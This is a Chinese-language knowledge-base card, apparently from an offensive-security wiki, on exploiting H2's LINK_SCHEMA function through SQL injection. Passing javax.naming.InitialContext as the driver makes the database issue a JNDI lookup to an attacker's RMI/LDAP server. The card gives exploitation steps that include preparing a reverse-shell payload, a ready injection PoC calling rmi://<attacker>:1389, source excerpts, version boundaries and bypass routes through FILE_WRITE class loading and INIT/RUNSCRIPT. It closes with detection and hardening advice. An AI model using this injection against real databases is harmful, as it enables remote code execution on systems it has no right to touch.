---
id: web-java-component-h2-link-schema-driver-classload-jndi
title: 'H2 LINK_SCHEMA 的 driver 参数类加载分支：填 javax.naming.InitialContext 让数据库自己打 JNDI，附 H2 2.1.x 全版本仅允许 java: 前缀的版本边界'
type: scenario
domain: web
path: web/java/component
technique: h2-link-schema-driver-loaduserclass-jndi
tags:
- java
- h2
- sqli
- link-schema
- jndi
- class-loading
- jdbc
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
affected_versions: 'JNDI 分支：H2 2.0.x < 2.0.206 无限制；2.1.x 全版本要求 URL 以 java: 开头（原文明确标记）'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T17:43:38+08:00'
  notes: 已对照原文及全部16张图核对：LinkSchemaFunction六参、JdbcUtils.getConnection分支、loadUserClass与allowedClasses默认星号、Context分支lookup及java前缀检查、2.1.210/2.0.204/2.0.206源码对照均一致；affected_versions与原文2.1.x全版本限制、2.0.x<2.0.206无限制一致；将原文实测改为原文对照源码（原文未演示低版本JNDI成功回连）；与H2 Console入口卡为同sink不同入口，不重复
url: /docs/web/java/component/web-java-component-h2-link-schema-driver-classload-jndi/
draft: false
kb_aliases:
- H2 LINK_SCHEMA JNDI
- link_schema javax.naming.InitialContext
- H2 注入 JNDI
- JdbcUtils.getConnection driver url
- loadUserClass allowedClasses
- H2 java scheme only JNDI
---

## 一句话结论

H2 表函数 `LINK_SCHEMA` 的 driver 参数并非只接受 JDBC 驱动：`JdbcUtils.getConnection` 对非 `jdbc:h2:` 开头的 URL 会先 `loadUserClass(driver)`（`h2.allowedClasses` 默认 `*` 全部放行），若类是 `java.sql.Driver` 则实例化后 `connect(url)`，若类是 `javax.naming.Context` 则实例化并 `lookup(url)`——因此在 H2 注入（或任何能控制 LINK_SCHEMA 参数的入口）里写 `link_schema('T2','javax.naming.InitialContext','rmi://attacker:1389/exp','','','PUBLIC')`，数据库就会自己向攻击者 RMI/LDAP 发起 JNDI 请求。版本边界（原文对照源码）：H2 2.1.x 全版本在 Context 分支强制 URL 以 `java:` 开头（否则抛 "Only java scheme is supported for JNDI lookups"），2.0.x < 2.0.206 无此限制。

## 原理

- **入口**：H2 内置表函数 `LINK_SCHEMA(targetSchema, driver, url, user, password, sourceSchema)` 可在任意 SQL 表达式/`union select ... from link_schema(...)` 中调用；`LinkSchemaFunction.getValue` 先 `session.getUser().checkAdmin()`（需管理员权限），再把六参交给 `JdbcUtils.getConnection(driver, url, user, password)`。
- **getConnection 分支（原文源码）**：
  - `url` 以 `Constants.START_URL`（`jdbc:h2:`）开头 → 直接 `new JdbcConnection(url, ...)`（driver 可空，走 H2 自身连接）；
  - 否则 `loadUserClass(driver)`：先看 `h2.allowedClasses` 系统属性（默认 `*`，即 `allowAllClasses=true`；否则按类名/前缀白名单校验），再 `Class.forName` 加载；
  - 类是 `java.sql.Driver` → `d.getDeclaredConstructor().newInstance().connect(url, props)`（user/password 进 Properties）；
  - 类是 `javax.naming.Context` → 新版本先 `if (!url.startsWith("java:")) throw new SQLException(...)`，通过后 `Context context = (Context) d.getDeclaredConstructor().newInstance(); DataSource ds = (DataSource) context.lookup(url);` 再 `ds.getConnection()`。
- **为什么能打 JNDI**：`javax.naming.InitialContext` 正是 `Context` 实现，实例化后直接把攻击者给的 `rmi://`/`ldap://` URL 交给 `lookup`，向攻击者 JNDI 服务发起请求；低版本 JDK 可远程 codebase 加载恶意类，高版本 JDK 需本地工厂/EL 等绕过（见 JNDI 目录既有卡）。
- **为什么限制后打不通**：`java:` 前缀把 lookup 限定在 JVM 本地命名空间（如 `java:comp/env`），攻击者无法控制其指向外部服务，rmi/ldap URL 在进入 lookup 前就被拒绝。
- **版本边界来源**：原文对照 `h2-2.1.210`、`h2-2.0.204`、`h2-2.0.206` 源码：2.1.x 全版本带 `java:` 检查；2.0.x 中低于 2.0.206 的版本无该检查。
- **同类旁路**：即使 2.1.x 挡掉 JNDI，`loadUserClass` 仍会 `Class.forName` 任意类（默认 `allowedClasses=*`），可改打「先把恶意 class 写到目标（FILE_WRITE），再让 driver=该 class 名，静态初始化块执行」的路线（见 SkyWalking 卡），或换 url→INIT 分支（见 link_schema INIT 卡）。

## 触发条件

- 目标使用 H2，且攻击者能控制 LINK_SCHEMA 的参数（SQL 注入的表函数调用最常见；单条 SELECT 内即可，无需堆叠）。
- 数据库当前用户具备 admin 权限（`checkAdmin` 校验，嵌入式默认 sa 通常满足）。
- H2 版本满足边界：JNDI 分支要求 2.0.x < 2.0.206（2.1.x 全版本被 `java:` 限制挡下）。
- `h2.allowedClasses` 未被收紧（默认 `*`）；目标可达攻击者 RMI/LDAP 服务；JDK 允许相应 JNDI 利用（高版本配本地工厂 gadget）。

## 利用步骤

1. 确认注入可调用表函数、列数可对齐（如 3 列 union），并用 `h2version()` 等回显确认 H2 版本处于 2.0.x < 2.0.206。
2. 攻击机起 JNDI 利用服务（RMI/LDAP），准备命令/反弹 shell 载荷，得到 `rmi://<attacker>:1389/xxx`。
3. 注入：`admin' union select 1,'1','1' from link_schema('TEST2','javax.naming.InitialContext','rmi://<attacker>:1389/xxx','','','PUBLIC')--`（driver 填第二参、url 填第三参；user/password 留空则最终 `ds.getConnection()` 无参调用）。
4. 数据库侧触发 `InitialContext.newInstance().lookup(url)`，观察攻击机 JNDI 服务收到请求、目标侧载荷执行。
5. 若被 `java:` 限制挡下：改用 link_schema 的 url→INIT/RUNSCRIPT 分支，或用 FILE_WRITE 写 class + driver=类名的 `Class.forName` 静态块路线。

## PoC

```sql
-- 注入串（列数按目标查询对齐）
admin' union select 1,'1','1' from link_schema(
  'TEST2', 'javax.naming.InitialContext', 'rmi://127.0.0.1:1389/exp', '', '', 'PUBLIC')--
```

关键源码（原文调试）：

```java
// LinkSchemaFunction.getValue
String driver = getValue(session, 1);
String url = getValue(session, 2);
Connection c2 = JdbcUtils.getConnection(driver, url, user, password);

// JdbcUtils.getConnection
if (url.startsWith(Constants.START_URL)) {          // "jdbc:h2:"
    return new JdbcConnection(url, ...);
}
Class<?> d = loadUserClass(driver);                   // h2.allowedClasses 默认 "*"
if (java.sql.Driver.class.isAssignableFrom(d)) {
    Driver driverInstance = (Driver) d.getDeclaredConstructor().newInstance();
    Connection connection = driverInstance.connect(url, prop);
    ...
} else if (javax.naming.Context.class.isAssignableFrom(d)) {
    if (!url.startsWith("java:"))                     // 2.1.x 全版本 / 2.0.206 起
        throw new SQLException("Only java scheme is supported for JNDI lookups", "08001");
    Context context = (Context) d.getDeclaredConstructor().newInstance();
    DataSource ds = (DataSource) context.lookup(url); // rmi/ldap 由这里发出
    ...
}
```

## 变体与关联

- 同一 LINK_SCHEMA 的 url 分支（`jdbc:h2:...;INIT=RUNSCRIPT FROM 'http://...'` 远程/本地脚本 RCE 与 concat 绕 WAF）：[[web-java-rce-h2-sqli-link-schema-init-runscript-concat-bypass]]。
- driver 类加载的静态块路线（2.1.x 限制 JNDI 后仍可用）：[[web-java-component-skywalking-graphql-metricname-sqli-h2-file-write-link-schema-rce]]（FILE_WRITE 写恶意 class，driver 填类名，`Class.forName` 初始化执行 static 块）。
- 同一 `JdbcUtils.getConnection` Context 分支的 Web 入口版本：[[web-java-component-h2-console-unauth-jndi-initialcontext-driver]]（H2 Console 表单直填 Driver Class；本卡补 2.1.x `java:` 版本边界与注入入口）。
- JNDI 利用与高版本绕过：[[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]、[[web-java-deserialization-jndi-high-version-beanfactory-el]]。
- INIT/RUNSCRIPT 语义与限制：[[web-java-component-h2-init-single-statement-trace-stacked-alias-groovy]]；URL 过滤绕过：[[web-java-component-h2-jdbc-url-filter-bypass-runscript]]。
- 边界：非 admin、`h2.allowedClasses` 收紧、H2 2.1.x/2.0.206+ 的 `java:` 限制、JDK 高版本禁远程 codebase 且无本地工厂、无法出站时 JNDI 分支不成立（但不影响类加载/INIT 分支）。

## 检测与防御

- SQL/请求日志出现 `LINK_SCHEMA` 与 `javax.naming.InitialContext`、`rmi://`/`ldap://`、`jdbc:h2:` 组合；H2 审计日志出现表函数调用与异常 "Only java scheme is supported for JNDI lookups"。
- 网络：H2/Java 进程主动外连 1099/1389/389 等 JNDI 端口或攻击者服务。
- 加固：SQL 参数化；H2 账号降权（checkAdmin 直接挡住 LINK_SCHEMA）；升级 H2（2.1.x/2.0.206 起的 `java:` 限制只封 JNDI 分支，仍需同步治理 INIT/RUNSCRIPT 与 `Class.forName` 路线）；收紧 `h2.allowedClasses`；JDK 关闭远程 codebase（`trustURLCodebase=false`）并限制应用出站。
